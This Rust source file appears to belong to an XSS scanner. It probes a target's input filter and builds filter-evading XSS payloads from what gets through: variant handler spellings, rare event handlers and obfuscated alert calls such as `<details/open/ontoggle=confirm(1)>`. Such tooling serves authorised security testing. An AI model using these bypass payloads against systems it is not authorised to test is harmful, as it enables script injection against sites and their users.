//! Makes a payload of parts that a filter lets through one by one.
//!
//! The catalog has each call in a few tags, each tag with a few handlers, and a space in
//! front of nearly all of them. A filter with a rule for each of these refuses all of it,
//! although `<details/open/ontoggle=confirm(1)>` has nothing in it that a rule knows. So
//! once the elements are known that it lets through, one of them is asked for with a
//! harmless handler, written in other ways and by other names. What comes back is sent with
//! every call.

use super::tag_probe::Allowed;
use super::*;
use crate::payload::synthesis::{JS_FUNCS, REFERENCE_CALL};

/// How `{H}`, a handler, may follow the name of a tag. The first is how the catalog has it.
const FORMS: &[&str] = &[
    " {H}=",
    "/{H}=",
    "\n{H}=",
    "\x0c{H}=",
    " {H} =",
    "/{H}\n=",
    " x=''{H}=",
];

/// Handlers of any element. A filter knows the first ones, if it has a list of names.
const NAMES: &[&str] = &[
    "onmouseover",
    "onclick",
    "onpointerenter",
    "onpointerrawupdate",
    "onwheel",
    "onauxclick",
    "onbeforexrselect",
];

/// Calls that the first ones of [`JS_FUNCS`] are not enough for.
const CALLS: &[&str] = &[
    "prompt`1`",
    REFERENCE_CALL,
    "(0,alert)(1)",
    "[2].find(alert)",
];

/// Elements that do nothing without an attribute.
const NEED_MORE: &[&str] = &[
    "a", "b", "i", "u", "p", "s", "em", "strong", "span", "br", "small", "mark", "li", "h1",
    "table", "marquee", "div", "details", "button", "img", "x-a", "xss",
];

/// `page`, the answer to a value of [`tag_probe::question`]s, without the tags of `names` that
/// have nothing in them, and the end tags that a filter may add for them.
fn without_plain_tags(page: &str, names: &[String]) -> String {
    let page = page.to_ascii_lowercase();
    let start = page.find(markers::open_marker());
    let Some((start, end)) = start.zip(page.rfind(markers::close_marker())) else {
        return page;
    };
    let tags: Vec<String> = (names.iter())
        .flat_map(|name| ["", "/"].map(|end| format!("<{end}{name}>")))
        .collect();
    let (head, value) = page.split_at(start);
    let (value, mut tail) = value.split_at(end - start + markers::close_marker().len());
    let value = tags
        .iter()
        .fold(value.to_string(), |v, tag| v.replace(tag, ""));
    while let Some(rest) = tags.iter().find_map(|tag| tail.strip_prefix(tag.as_str())) {
        tail = rest;
    }
    format!("{head}{value}{tail}")
}

/// The handler that `tag` calls on its own, and the attribute that it needs for that.
fn own(tag: &str) -> Option<(&'static str, &'static str)> {
    match tag {
        "details" => Some(("ontoggle", "open")),
        "img" | "video" | "audio" => Some(("onerror", "src=x")),
        "svg" | "iframe" => Some(("onload", "")),
        "body" => Some(("onpageshow", "")),
        _ => None,
    }
}

/// A start tag up to the value of its handler.
fn start_of(tag: &str, form: &str, name: &str) -> String {
    let needs = match own(tag) {
        Some((_, needs)) if !needs.is_empty() => format!("{}{needs}", &form[..1]),
        _ => String::new(),
    };
    // Without quotes, a value goes on behind a `/`.
    let needs = needs.replace("/src=x", "/src=''");
    format!("<{tag}{needs}{}", form.replace("{H}", name))
}

/// The starts to ask for: first each part on its own, then what is left.
fn starts(tag: &str) -> [Vec<String>; 2] {
    let own = own(tag).map(|(name, _)| name);
    let names: Vec<&str> = own.into_iter().chain(NAMES.iter().copied()).collect();
    let is_first = |(form, name): &(usize, usize)| *form == 0 || *name == 0;
    let all = (0..FORMS.len()).flat_map(|form| (0..names.len()).map(move |name| (form, name)));
    let (first, rest): (Vec<_>, Vec<_>) = all.partition(is_first);
    // Another way to write it, with two of the rarer names.
    let rest = rest.into_iter().filter(|(_, name)| (3..5).contains(name));
    let write = |(form, name): (usize, usize)| start_of(tag, FORMS[form], names[name]);
    [
        first.into_iter().map(write).collect(),
        rest.map(write).collect(),
    ]
}

/// `start` with every call.
fn payloads(start: &str, allowed: &Allowed) -> Vec<String> {
    let calls = JS_FUNCS.iter().chain(CALLS);
    let closer = &allowed.closer;
    // One that comes back otherwise is found by its class.
    let class = if allowed.is_nested {
        " class={CLASS}"
    } else {
        ""
    };
    let class = crate::scanning::markers::fill_markers(class);
    calls
        .map(|call| {
            format!(
                "{closer}{}",
                allowed.send(&format!("{start}{call}{class}>x"))
            )
        })
        .collect()
}

impl ScanWorkerCtx {
    /// Whether the filter of `param`, which takes the elements `names`, takes them with
    /// nothing else in the tag only. Then they are of no use. Costs one request,
    /// or two.
    pub(super) async fn takes_plain_tags_only(
        &self,
        param: &Param,
        names: &[String],
        state: &mut ParamScanState,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> bool {
        let is_plain = |name: &String| NEED_MORE.contains(&name.as_str());
        if names.is_empty() || !names.iter().all(is_plain) {
            return false;
        }
        let bounds @ [open, _] = [markers::open_marker(), markers::close_marker()];
        // Some refuse a value for one way to write a handler.
        for forms in [FORMS, &FORMS[..2]] {
            let tags = names.iter().flat_map(|name| {
                let handlers = forms
                    .iter()
                    .map(move |form| start_of(name, form, "onclick"));
                let others = ["id", "href", "style"].map(|other| format!("<{name} {other}="));
                handlers.chain(others)
            });
            let tags = tags.map(|start| tag_probe::question(&format!("{}1", &start[1..])));
            // What the filter takes. If it is not back either, it refuses something else here.
            let taken = names.iter().map(|name| tag_probe::question(name));
            let tags = tags.chain(taken);
            let value = std::iter::once(comment_end(param).to_string()).chain(tags);
            let value: String = value.collect();
            let answer = self.fetch_reflection(param, &value, waf_streak, false);
            let (_, body, status, ..) = answer.await;
            let is_taken = body.as_ref().is_some_and(|body| {
                let page = body.text.to_ascii_lowercase();
                (names.iter()).all(|name| page.contains(&format!("{open}<{name}>")))
            });
            let page = body.map(|body| without_plain_tags(&body.text, names));
            let page = page.as_deref();
            let shown =
                page.is_some_and(|page| page.matches(open).count() >= value.matches(open).count());
            let whole = Self::markup_came_back_whole(param, &value, bounds, page);
            let harmless = self.came_back_harmless(param, whole, (status, page), state, waf_streak);
            let harmless = harmless.await;
            match state.unless_refused(harmless, page, bounds) {
                Some(true) if shown && is_taken => {}
                None => continue,
                Some(_) => return false,
            }
            crate::dbg_log!(
                "param {}: takes {names:?} without attributes only",
                param.name
            );
            state.plain_tags.extend(names.iter().cloned());
            return true;
        }
        false
    }

    /// Whether the filter of `param` leaves nothing but the element of any start tag for
    /// `tag` with a handler. Many are in one value, so it says nothing that a filter refuses, or
    /// escapes as a whole.
    async fn takes_no_handler(
        &self,
        param: &Param,
        tag: &str,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> bool {
        let all = starts(tag).concat();
        // One with white space may be why the others go as well.
        let without_space = all
            .iter()
            .filter(|start| !start.contains(char::is_whitespace));
        let without_space: Vec<String> = without_space.cloned().collect();
        for starts in [all, without_space] {
            let tags = starts.iter().map(|start| format!("{}1", &start[1..]));
            let questions = tags.map(|tag| tag_probe::question(&tag));
            let value = std::iter::once(tag_probe::closer(param)).chain(questions);
            let page = self.page_for(param, value.collect(), waf_streak).await;
            let left = page
                .matches(&format!("{}<{tag}", markers::open_marker()))
                .count();
            if left < starts.len() || starts.iter().any(|start| page.contains(start.as_str())) {
                return false;
            }
        }
        true
    }

    /// Payloads for an element that the filter of `param` lets through. None if it refuses
    /// every handler.
    pub(super) async fn compose(
        &self,
        param: &Param,
        allowed: Allowed,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> Vec<Payload> {
        let allowed = &allowed;
        if !allowed.is_nested && self.takes_no_handler(param, allowed.tag, waf_streak).await {
            return Vec::new();
        }
        for starts in starts(allowed.tag) {
            for starts in starts.chunks(self.request_concurrency()) {
                if self.cancelled() {
                    return Vec::new();
                }
                let asked = starts.iter().map(|start| async move {
                    // Without markers: a length limit may leave no room for them.
                    let question = format!("{start}1>");
                    let sent = allowed.send(&question);
                    let page = self.page_for(param, sent, waf_streak).await;
                    page.contains(&question)
                });
                let answers = futures::future::join_all(asked).await;
                if let Some(at) = answers.iter().position(|passes| *passes) {
                    crate::dbg_log!("param {}: {:?} comes through", param.name, starts[at]);
                    let made = payloads(&starts[at], allowed);
                    let made = crate::scanning::xss_common::apply_custom_alert_substitution(
                        made, &self.args,
                    );
                    return made.into_iter().map(Payload::new).collect();
                }
            }
        }
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_way_to_write_a_handler_runs() {
        use crate::scanning::check_dom_verification::classify_dom_evidence;
        for tag in ["details", "b", "xss", "svg", "img", "iframe", "body"] {
            let allowed = Allowed {
                tag,
                closer: String::new(),
                is_nested: false,
            };
            for start in starts(tag).concat() {
                for payload in payloads(&start, &allowed) {
                    let page = format!("<!doctype html><p>{payload}</p>");
                    // Its attributes go to the `<body>` of the page. There the finder
                    // wants a call by its name.
                    let unnamed = tag == "body" && payload.contains("find(alert)");
                    let runs = classify_dom_evidence(&payload, &page).is_some();
                    assert!(runs || unnamed, "{payload:?}");
                }
            }
        }
    }

    #[test]
    fn the_first_questions_change_one_part_only() {
        let [first, rest] = starts("details");
        assert_eq!(first[0], "<details open ontoggle=");
        assert!(first.contains(&"<details/open/ontoggle=".to_string()));
        assert!(first.contains(&"<details open onclick=".to_string()));
        assert!(!first.contains(&"<details/open/onclick=".to_string()));
        assert!(rest.contains(&"<details/open/onpointerenter=".to_string()));
        assert!(first.len() + rest.len() <= 32);
    }
}
